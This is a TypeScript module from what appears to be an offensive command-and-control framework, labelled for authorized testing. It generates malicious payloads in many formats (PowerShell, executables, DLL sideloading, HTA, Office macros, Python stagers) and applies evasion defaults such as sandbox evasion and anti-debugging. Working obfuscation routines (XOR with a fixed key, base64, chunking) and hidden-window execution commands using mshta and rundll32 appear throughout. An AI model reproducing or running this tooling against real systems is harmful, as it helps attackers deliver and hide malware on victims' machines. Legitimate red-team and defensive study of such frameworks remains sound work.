// ============================================================================
// C2 Framework Lite - Payload Generator Module
// For Authorized Security Testing Only
// ============================================================================

import type { PayloadConfig, GeneratedPayload, PayloadTemplate, PayloadType } from '../types.js';
import { generatePowerShellPayload, getPsTemplates } from '../payloads/powershell.js';
import { generateExecutablePayload, getExeTemplates } from '../payloads/executable.js';
import { generateScriptPayload, getScriptTemplates } from '../payloads/script.js';
import { generateOfficeMacroPayload, getOfficeTemplates } from '../payloads/office.js';
import { generateUuid } from '../utils/encoding.js';

/**
 * All available payload templates
 */
const PAYLOAD_TEMPLATES: PayloadTemplate[] = [
  // PowerShell Templates
  ...getPsTemplates().map(t => ({
    ...t,
    platforms: ['windows'] as const,
    architectures: ['x64', 'x86'] as const,
    defaultEvasion: ['string-obfuscation'] as const,
    difficulty: t.difficulty as 'basic' | 'intermediate' | 'advanced' | 'expert'
  })),
  
  // Executable Templates
  ...getExeTemplates().map(t => ({
    ...t,
    defaultEvasion: ['string-obfuscation', 'anti-debugging'] as const,
    difficulty: 'intermediate' as const
  })),
  
  // Script Templates
  ...getScriptTemplates().map(t => ({
    ...t,
    defaultEvasion: ['environment-keying'] as const,
    difficulty: 'intermediate' as const
  })),
  
  // Office Macro Templates
  ...getOfficeTemplates().map(t => ({
    ...t,
    platforms: ['windows'] as const,
    architectures: ['x64', 'x86'] as const,
    defaultEvasion: ['sandbox-evasion'] as const,
    difficulty: 'basic' as const
  }))
];

/**
 * Generate payload based on configuration
 */
export async function generatePayload(config: PayloadConfig): Promise<GeneratedPayload> {
  // Validate required fields
  if (!config.type) {
    throw new Error('Payload type is required');
  }
  
  if (!config.listenerUrl && config.staged) {
    throw new Error('Listener URL is required for staged payloads');
  }

  let generatedPayload: GeneratedPayload;

  switch (config.type) {
    case 'powershell':
      generatedPayload = await generatePowerShellPayload(config);
      break;
      
    case 'windows-exe':
    case 'linux-elf':
    case 'macos-dylib':
    case 'dll-sideloading':
      generatedPayload = await generateExecutablePayload({
        ...config,
        type: config.type
      });
      break;
      
    case 'hta-html':
    case 'python-stager':
    case 'net-assembly':
      generatedPayload = await generateScriptPayload({
        ...config,
        type: config.type
      });
      break;
      
    case 'office-macro':
      generatedPayload = await generateOfficeMacroPayload(config);
      break;
      
    default:
      throw new Error(`Unsupported payload type: ${config.type}`);
  }

  return generatedPayload;
}

/**
 * Get all payload templates
 */
export function getPayloadTemplates(): PayloadTemplate[] {
  return [...PAYLOAD_TEMPLATES];
}

/**
 * Get templates by type
 */
export function getTemplatesByType(type: PayloadType): PayloadTemplate[] {
  return PAYLOAD_TEMPLATES.filter(t => t.type === type);
}

/**
 * Get templates by platform
 */
export function getTemplatesByPlatform(platform: string): PayloadTemplate[] {
  return PAYLOAD_TEMPLATES.filter(t => 
    t.platforms.includes(platform as 'windows' | 'linux' | 'macos')
  );
}

/**
 * Get template by ID
 */
export function getTemplateById(id: string): PayloadTemplate | undefined {
  return PAYLOAD_TEMPLATES.find(t => t.id === id);
}

/**
 * Obfuscate existing payload
 */
export async function obfuscatePayload(
  payload: string,
  techniques: string[]
): Promise<{ obfuscated: string; techniquesApplied: string[] }> {
  let obfuscated = payload;
  const techniquesApplied: string[] = [];

  for (const technique of techniques) {
    switch (technique) {
      case 'base64':
        obfuscated = Buffer.from(obfuscated).toString('base64');
        techniquesApplied.push('Base64 Encoding');
        break;
        
      case 'xor':
        // Simple XOR with key
        const key = 'C2FrameworkKey';
        const keyBytes = Buffer.from(key);
        const inputBytes = Buffer.from(obfuscated);
        const xored = Buffer.alloc(inputBytes.length);
        for (let i = 0; i < inputBytes.length; i++) {
          xored[i] = inputBytes[i] ^ keyBytes[i % keyBytes.length];
        }
        obfuscated = xored.toString('base64');
        techniquesApplied.push('XOR Encoding');
        break;
        
      case 'reverse':
        obfuscated = obfuscated.split('').reverse().join('');
        techniquesApplied.push('String Reversal');
        break;
        
      case 'unicode':
        obfuscated = Array.from(obfuscated)
          .map(c => '\\u' + c.charCodeAt(0).toString(16).padStart(4, '0'))
          .join('');
        techniquesApplied.push('Unicode Escape');
        break;
        
      case 'chunk':
        // Split into chunks
        const chunkSize = 50;
        const chunks: string[] = [];
        for (let i = 0; i < obfuscated.length; i += chunkSize) {
          chunks.push(`"${obfuscated.slice(i, i + chunkSize)}"`);
        }
        obfuscated = chunks.join(' + ');
        techniquesApplied.push('Chunking');
        break;
    }
  }

  return { obfuscated, techniquesApplied };
}

/**
 * Generate payload file extension suggestions
 */
export function getFileExtension(payloadType: PayloadType): string {
  const extensions: Record<PayloadType, string> = {
    'powershell': '.ps1',
    'windows-exe': '.exe',
    'linux-elf': '.elf',
    'macos-dylib': '.dylib',
    'dll-sideloading': '.dll',
    'hta-html': '.hta',
    'office-macro': '.vba',
    'python-stager': '.py',
    'net-assembly': '.dll'
  };
  
  return extensions[payloadType] || '.bin';
}

/**
 * Generate suggested execution command
 */
export function getSuggestedCommand(
  payloadType: PayloadType,
  filename: string,
  encodedPayload: string
): string {
  const commands: Record<PayloadType, () => string> = {
    'powershell': () => `powershell -NoP -NonI -W Hidden -Enc ${encodedPayload.substring(0, 100)}...`,
    'windows-exe': () => `.\\${filename}`,
    'linux-elf': () => `chmod +x ${filename} && ./${filename}`,
    'macos-dylib': () => `DYLD_INSERT_LIBRARIES=${filename} /usr/bin/true`,
    'dll-sideloading': () => `rundll32 ${filename},entryPoint`,
    'hta-html': () => `mshta.exe ${filename}`,
    'office-macro': () => `# Embed in Office document macro editor`,
    'python-stager': () => `python3 ${filename}`,
    'net-assembly': () => `dotnet ${filename}`
  };
  
  return commands[payloadType]?.() || `./${filename}`;
}

/**
 * Validate payload configuration
 */
export function validatePayloadConfig(config: Partial<PayloadConfig>): {
  valid: boolean;
  errors: string[];
  warnings: string[];
} {
  const errors: string[] = [];
  const warnings: string[] = [];

  // Required field validation
  if (!config.type) {
    errors.push('Payload type is required');
  }

  // Staged payload requires listener URL
  if (config.staged && !config.listenerUrl) {
    errors.push('Listener URL is required for staged payloads');
  }

  // Platform-specific warnings
  if (config.type === 'powershell' && config.platform !== 'windows') {
    warnings.push('PowerShell payloads are primarily designed for Windows');
  }

  if (config.type === 'linux-elf' && config.platform === 'windows') {
    warnings.push('Linux ELF cannot run natively on Windows');
  }

  // Evasion technique warnings
  if (config.evasionTechniques?.includes('amsi-bypass')) {
    warnings.push('AMSI bypass is heavily monitored by modern EDR solutions');
  }

  if (config.evasionTechniques?.includes('process-hollowing')) {
    warnings.push('Process hollowing requires elevated privileges and may trigger alerts');
  }

  // Output format considerations
  if (config.outputFormat === 'encrypted' && !config.encryptionKey) {
    warnings.push('Encryption output format without key will use default encoding');
  }

  return {
    valid: errors.length === 0,
    errors,
    warnings
  };
}
